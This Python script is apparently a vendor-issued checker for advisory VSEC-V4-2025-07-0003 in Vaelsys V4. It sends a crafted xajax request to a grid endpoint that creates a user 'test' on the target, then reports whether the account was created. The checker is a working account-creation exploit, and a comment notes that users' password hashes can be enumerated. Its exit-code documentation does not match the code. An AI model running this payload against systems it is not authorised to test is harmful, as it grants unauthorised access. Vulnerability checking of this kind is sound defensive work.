#!/usr/bin/env python3

import sys
import re
import logging
import requests
import argparse
import http.client
import urllib.parse

logger = logging.getLogger(__name__)

class ColorFormatter(logging.Formatter):
    LEVEL_COLORS = {
        "DEBUG": "\033[36m",     # Cyan
        "INFO": "\033[32m",      # Green
        "WARNING": "\033[33m",   # Yellow
        "ERROR": "\033[31m",     # Red
        "CRITICAL": "\033[41m",  # Red background
    }

    RESET = "\033[0m"

    def format(self, record):
        levelname = record.levelname
        color = self.LEVEL_COLORS.get(levelname, "")
        colored_level = f"{color}{levelname}{self.RESET}"

        # Replace only the levelname in the formatted message
        record.levelname = colored_level
        message = super().format(record)
        record.levelname = levelname

        return message

def setup_logging(level):
    logger = logging.getLogger()
    logger.setLevel(level)

    handler = logging.StreamHandler(sys.stdout)
    formatter = ColorFormatter(
        "[%(levelname)s] %(message)s"
    )
    handler.setFormatter(formatter)

    logger.handlers.clear()
    logger.addHandler(handler)

def get_log_level(verbosity):
    if verbosity >= 3:
        return logging.DEBUG
    elif verbosity == 2:
        return logging.INFO
    else:
        return logging.WARNING

def is_php_session_logged_in(target_host, target_port, cookies=None):
    """
    Use restricted alarm.php dashboard to check if a session is logged in or not.
    If a session is logged in, getting the page will succeed, if a redirect is
    received, that means that the session is not logged in.
    """
    url = f"http://{target_host}:{target_port}/alarm.php"

    response = requests.get(
        url,
        allow_redirects=False,
        cookies=cookies
    )

    # If redirect to index, PHP is not logged in
    if response.status_code in (301, 302, 303, 307, 308):
        location = response.headers.get("Location", "")
        if "index.php" in location:
            return False

    return True

def _check_VSEC_V4_2025_07_0003_body(body):
    if "\'test\'" in body:
        return True
    return False

def check_VSEC_V4_2025_07_0003(target_host, target_port, php_session):
    # The first user (usually the admin user). Through enumeration, it's possible 
    # to obtain the MD4-encrypted hash values of all users' passwords.
    payload = "xajax=save&xajaxr=1752633961171&xajaxargs[]=Users&xajaxargs[]=auth&xajaxargs[]=%3Cxjxquery%3E%3Cq%3E_qf__dataobjects_auth%3D%26id%3D%26password%3D123456%26username%3Dtest%26newpassword%3D123456abc%26repassword%3D123456abc%26expirationTime%3D%26profile%3D1%26language%3Den%26__submit__%3DSubmit%3C%2Fq%3E%3C%2Fxjxquery%3E"

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
        "Content-Type": "application/x-www-form-urlencoded"
    }

    cookies = {
        "PHPSESSID": php_session
    }

    logger.info(f"Sending payload to {target_host}:{target_port} with session {php_session}: {payload}")

    try:
        url = f"http://{target_host}:{target_port}/grid/vgrid_server.php"

        session_logged_in = is_php_session_logged_in(target_host, target_port, cookies)

        response = requests.post(
            url,
            data=payload,
            headers=headers,
            cookies=cookies,
            timeout=10,
            allow_redirects=True  # default = True
        )

        body = response.text
        logger.debug(f"Server returned: {body}")

        if session_logged_in:
            logger.info("Used authorized (logged in) PHP session")
        else:
            logger.info("Used not authorized PHP session")

        if response.status_code == 200:
            user_created = _check_VSEC_V4_2025_07_0003_body(body)
            result = user_created
        elif not session_logged_in and response.status_code == 401:
            user_created = _check_VSEC_V4_2025_07_0003_body(body)
            result = user_created
        else:
            logging.error(f"Server returned unexpected code {response.status_code}")
            result = None

        return result

    except Exception as e:
        logging.exception(f"An exception has been thrown: {e}")
        return None


def main():
    logging.basicConfig(encoding='utf-8', level=logging.DEBUG)

    parser = argparse.ArgumentParser(
        description="Vaelsys V4 Vulnerability checker for VSEC-V4-2025-07-0003.\n\n" \
                    "Reurns 0 on VULNERABLE, 2 when NOT VULNERABLE and 3 if test was not performed.\n\n" \
                    "Please visit Vaelsys security advisory for more details about VSEC-V4-2025-07-0003.\n\n"
                    "To report a new security vulnerability in VaelsysV4 or any other Vaelsys product, " \
                    "please email security@vaelsys.com as described in our vulnerability reporting policy "
                    "on the main security advisory page.",
        formatter_class=argparse.RawTextHelpFormatter
    )

    parser.add_argument(
        "-H", "--host",
        required=True,
        help="Target host or IP address"
    )

    parser.add_argument(
        "-p", "--port",
        required=True,
        type=int,
        help="Target device port"
    )

    parser.add_argument(
        "-s", "--session",
        required=True,
        help="Valid PHP session ID (PHPSESSID)"
    )


    parser.add_argument(
        "-v", "--verbose",
        action="count",
        default=1,
        help=(
            "Increase verbosity level. Default silent.\n"
            "-v     WARNING\n"
            "-vv    INFO\n"
            "-vvv   DEBUG"
        )
    )

    args = parser.parse_args()

    setup_logging(get_log_level(args.verbose))

    result = check_VSEC_V4_2025_07_0003(
        args.host,
        args.port,
        args.session
    )

    if result is None:
        logger.info('Test could not be performed as an error occurred during test.')
        sys.exit(2)
    elif result:
        logger.info("User 'test' created")
        sys.exit(0)
    else:
        logger.info("User 'test' not created.")
        sys.exit(1)


if __name__ == "__main__":
    main()
